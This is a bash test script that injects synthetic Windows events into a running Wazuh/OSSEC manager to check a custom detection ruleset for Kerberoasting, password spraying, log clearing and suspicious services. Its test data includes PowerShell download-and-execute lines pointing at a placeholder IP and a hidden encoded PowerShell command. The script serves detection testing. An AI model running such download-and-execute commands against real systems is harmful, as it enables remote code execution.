#!/usr/bin/env bash
# End-to-end tests for socblitz-windows-tuning.xml against the RUNNING manager.
# Injects synthetic event-channel events (see inject-winevt.py) and checks
# which rule alerted in /var/ossec/logs/alerts/alerts.json. Each scenario uses
# its own Computer name (SB-T-<n>) so results can't bleed into each other and
# the test alerts are easy to delete afterwards.
#
#   sudo ./run-windows-tests.sh          # ~7 minutes (slow brute-force scenario)
#   sudo ./run-windows-tests.sh --fast   # skips the 6-minute correlation scenarios
set -uo pipefail
cd "$(dirname "$0")"
INJ=./inject-winevt.py; ALERTS=/var/ossec/logs/alerts/alerts.json
FAST=0; [[ "${1:-}" == "--fast" ]] && FAST=1
PASS=0; FAIL=0; RUN=$$
inject() { $INJ "$@"; }
# expect <computer> <rule id regex or "none"> <label>
expect() {
  local comp="$1" want="$2" label="$3" got
  got="$(grep "\"computer\":\"${comp}\"" "$ALERTS" 2>/dev/null | python3 -c "
import sys,json
ids=[]
for l in sys.stdin:
    a=json.loads(l); ids.append(f\"{a['rule']['id']}(L{a['rule']['level']})\")
print(' '.join(ids) if ids else 'none')")"
  if [[ "${want}" == "none" && "${got}" == "none" ]] || [[ "${want}" != "none" && "${got}" =~ ${want} ]]; then
    PASS=$((PASS+1)); printf "  PASS  %-58s %s\n" "${label}" "${got}"
  else
    FAIL=$((FAIL+1)); printf "  FAIL  %-58s got: %s  wanted: %s\n" "${label}" "${got}" "${want}"
  fi
}
C() { echo "SB-T-${RUN}-$1"; }
SEC="--channel Security"

if [[ ${FAST} -eq 0 ]]; then
  echo "== starting slow brute force in the background (10 x 4625 from 203.0.113.60, 35 s apart) =="
  ( for i in $(seq 1 10); do inject 4625 $SEC --audit failure --computer "$(C bf)" -d TargetUserName="spray${i}" -d TargetDomainName=CORP -d LogonType=3 -d IpAddress=203.0.113.60 -d Status=0xC000006D -d SubStatus=0xC000006A; sleep 35; done ) &
  BF_PID=$!
fi

echo "== atomic scenarios =="
inject 4634 $SEC --audit success --computer "$(C 01)" -d TargetUserName=lo1 -d LogonType=3
inject 4624 $SEC --audit success --computer "$(C 02)" -d TargetUserName=nk1 -d LogonType=3 -d AuthenticationPackageName=Kerberos -d IpAddress=-
inject 4624 $SEC --audit success --computer "$(C 03)" -d TargetUserName=nt1 -d LogonType=3 -d AuthenticationPackageName=NTLM -d IpAddress=10.5.5.5 -d WorkstationName=WS03
inject 4624 $SEC --audit success --computer "$(C 04)" -d TargetUserName='WS99$' -d LogonType=3 -d AuthenticationPackageName=Kerberos
inject 4624 $SEC --audit success --computer "$(C 05)" -d TargetUserName=ia1 -d LogonType=2 -d WorkstationName=WS01
inject 4624 $SEC --audit success --computer "$(C 06)" -d TargetUserName=rdp1 -d TargetDomainName=CORP -d LogonType=10 -d IpAddress=203.0.113.50
inject 4624 $SEC --audit success --computer "$(C 07)" -d TargetUserName=rdp2 -d TargetDomainName=CORP -d LogonType=10 -d IpAddress=10.1.1.1
inject 4769 $SEC --audit success --computer "$(C 08)" -d TargetUserName=kb1@CORP.LOCAL -d ServiceName=sqlsvc -d TicketEncryptionType=0x17 -d Status=0x0 -d IpAddress=::ffff:10.1.2.3
inject 4769 $SEC --audit success --computer "$(C 09)" -d TargetUserName=kb2@CORP.LOCAL -d ServiceName=sqlsvc -d TicketEncryptionType=0x12 -d Status=0x0 -d IpAddress=::ffff:10.1.2.3
inject 4769 $SEC --audit success --computer "$(C 10)" -d TargetUserName=kb3@CORP.LOCAL -d ServiceName=krbtgt -d TicketEncryptionType=0x17 -d Status=0x0 -d IpAddress=::ffff:10.1.2.3
inject 4625 $SEC --audit failure --computer "$(C 11)" -d TargetUserName=tr1 -d LogonType=3 -d IpAddress=127.0.0.1
inject 1102 $SEC --provider Microsoft-Windows-Eventlog --level 4 --computer "$(C 12)" -d SubjectUserName=eve
inject 104 --channel System --provider Microsoft-Windows-Eventlog --level 4 --computer "$(C 13)" -d SubjectUserName=eve -d Channel=System
inject 7040 --channel System --level 4 --computer "$(C 14)" -d param1="Windows Defender Antivirus Service" -d param2="auto start" -d param3="disabled" -d param4=WinDefend
inject 7040 --channel System --level 4 --computer "$(C 15)" -d param1="Background Intelligent Transfer Service" -d param2="demand start" -d param3="auto start" -d param4=BITS
inject 7045 --channel System --level 4 --computer "$(C 16)" -d ServiceName=Updater -d ImagePath='C:\Users\Public\upd.exe' -d ServiceType="user mode service" -d StartType="demand start"
inject 7045 --channel System --level 4 --computer "$(C 17)" -d ServiceName=FooBackup -d ImagePath='C:\Program Files\Foo\foosvc.exe' -d ServiceType="user mode service" -d StartType="auto start"
inject 4698 $SEC --audit success --computer "$(C 18)" -d SubjectUserName=bob -d TaskName='\Updater' -d TaskContent='<Task><Actions><Exec><Command>powershell.exe</Command><Arguments>-w hidden -e AAAA</Arguments></Exec></Actions></Task>'
inject 4698 $SEC --audit success --computer "$(C 19)" -d SubjectUserName=bob -d TaskName='\Backup' -d TaskContent='<Task><Actions><Exec><Command>C:\Program Files\Foo\backup.exe</Command></Exec></Actions></Task>'
inject 4616 $SEC --audit success --computer "$(C 20)" -d SubjectUserName='LOCAL SERVICE' -d PreviousTime=1 -d NewTime=2
inject 4616 $SEC --audit success --computer "$(C 21)" -d SubjectUserName=tm1 -d PreviousTime=1 -d NewTime=2
PS="--channel Microsoft-Windows-PowerShell/Operational --level 5"
inject 4104 $PS --computer "$(C 22)" -d ScriptBlockId=a1 -d ScriptBlockText="IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a.ps1')" -d Path=""
inject 4104 $PS --computer "$(C 23)" -d ScriptBlockId=a2 -d ScriptBlockText='Get-ChildItem -Recurse C:\temp | Copy-Item -Destination D:\bak' -d Path=""
inject 4104 $PS --computer "$(C 24)" -d ScriptBlockId=a3 -d ScriptBlockText="Get-ItemProperty -Path HKLM:\Software\X; IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/b.ps1')" -d Path=""
inject 4104 $PS --computer "$(C 25)" -d ScriptBlockId=a4 -d ScriptBlockText='powershell.exe -nop -w hidden -e SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA' -d Path=""
inject 6416 $SEC --audit success --computer "$(C 26)" -d DeviceDescription="USB Mass Storage Device" -d ClassName=USB
inject 4740 $SEC --audit success --computer "$(C 27)" -d TargetUserName=lk1 -d TargetDomainName=WS-ATTACKER -d SubjectUserName='DC01$'
inject 4740 $SEC --audit success --computer "$(C 27)" -d TargetUserName=lk2 -d TargetDomainName=WS-ATTACKER -d SubjectUserName='DC01$'
inject 4740 $SEC --audit success --computer "$(C 27)" -d TargetUserName=lk3 -d TargetDomainName=WS-ATTACKER -d SubjectUserName='DC01$'
sleep 6

expect "$(C 01)" none                 "4634 logoff -> silent (60137 now L2)"
expect "$(C 02)" none                 "4624 type 3 Kerberos, no IP -> silent (100101 L2)"
expect "$(C 03)" '9265[27]\(L3\)'     "4624 type 3 NTLM -> visible at L3, not L6"
expect "$(C 04)" none                 "4624 machine account -> silent (100100 L0)"
expect "$(C 05)" '60118\(L3\)'        "4624 interactive (control) -> still L3"
expect "$(C 06)" '100104\(L10\)'      "4624 RDP from public IP -> L10"
expect "$(C 07)" '92653\(L3\)'        "4624 RDP from private IP (control) -> L3"
expect "$(C 08)" '100103\(L10\)'      "4769 RC4 ticket for service account -> Kerberoasting L10"
expect "$(C 09)" none                 "4769 AES ticket -> silent"
expect "$(C 10)" none                 "4769 RC4 for krbtgt -> silent (not roastable)"
expect "$(C 11)" none                 "4625 from trusted IP -> suppressed (100130 L2)"
expect "$(C 12)" '63103\(L12\)'       "1102 Security log cleared -> L12 (was 5)"
expect "$(C 13)" '63104\(L12\)'       "104 System log cleared -> L12 (was 5)"
expect "$(C 14)" '100115\(L10\)'      "7040 Defender set to disabled -> L10"
expect "$(C 15)" none                 "7040 BITS start type changed -> silent (61104 L2)"
expect "$(C 16)" '100116\(L12\)'      "7045 service from C:\\Users\\Public -> L12"
expect "$(C 17)" '61138\(L5\)'        "7045 ordinary service (control) -> L5"
expect "$(C 18)" '100117\(L10\)'      "4698 task running hidden powershell -> L10"
expect "$(C 19)" '60228\(L4\)'        "4698 ordinary task (control) -> L4"
expect "$(C 20)" none                 "4616 time change by LOCAL SERVICE -> silent"
expect "$(C 21)" '60132\(L5\)'        "4616 time change by a user (control) -> L5"
expect "$(C 22)" '100119\(L12\)'      "4104 download-and-execute -> L12"
expect "$(C 23)" '9182[06]\(L[23]\)|91826\(L2\)' "4104 Get-ChildItem/Copy-Item -> telemetry level"
expect "$(C 24)" '100119\(L12\)'      "4104 Get-ItemProperty + IEX download -> L12 (not swallowed by 91807)"
expect "$(C 25)" '100119\(L12\)'      "4104 -nop -w hidden -e <base64> -> L12"
expect "$(C 26)" '60227\(L5\)'        "6416 USB device -> L5 (was 8)"
expect "$(C 27)" '100112\(L12\)'      "3 lockouts, 3 accounts -> spraying L12"

if [[ ${FAST} -eq 0 ]]; then
  echo "== waiting for the slow brute force to finish =="
  wait ${BF_PID}; sleep 6
  expect "$(C bf)" '100111\(L10\)'   "10 x 4625 slow, 10 users, one IP -> spraying L10 (60204 silent)"
  expect "$(C bf)" '100110\(L11\)'   "                                   -> brute force L11"
  if grep -q "\"computer\":\"$(C bf)\"" "$ALERTS" && grep "\"computer\":\"$(C bf)\"" "$ALERTS" | grep -q '"id":"60204"'; then
    FAIL=$((FAIL+1)); echo "  FAIL  stock 60204 fired on the slow attacker (should not: 8 in 240 s)"
  else PASS=$((PASS+1)); echo "  PASS  stock 60204 did not fire on the slow attacker"; fi
  inject 4624 $SEC --audit success --computer "$(C bf)" -d TargetUserName=spray3 -d TargetDomainName=CORP -d LogonType=3 -d AuthenticationPackageName=NTLM -d IpAddress=203.0.113.60 -d WorkstationName=KALI
  sleep 6
  expect "$(C bf)" '100113\(L12\)'   "then a successful logon from that IP -> L12"
fi

echo; echo "== ${PASS} passed, ${FAIL} failed =="
echo "test alerts carry computer names SB-T-${RUN}-*; delete from the indexer with:"
echo "  curl -sk -u admin:PASS -X POST 'https://127.0.0.1:9200/socblitz-alerts-*/_delete_by_query' -H 'content-type: application/json' -d '{\"query\":{\"prefix\":{\"data.win.system.computer\":\"SB-T-\"}}}'"
[[ ${FAIL} -eq 0 ]]
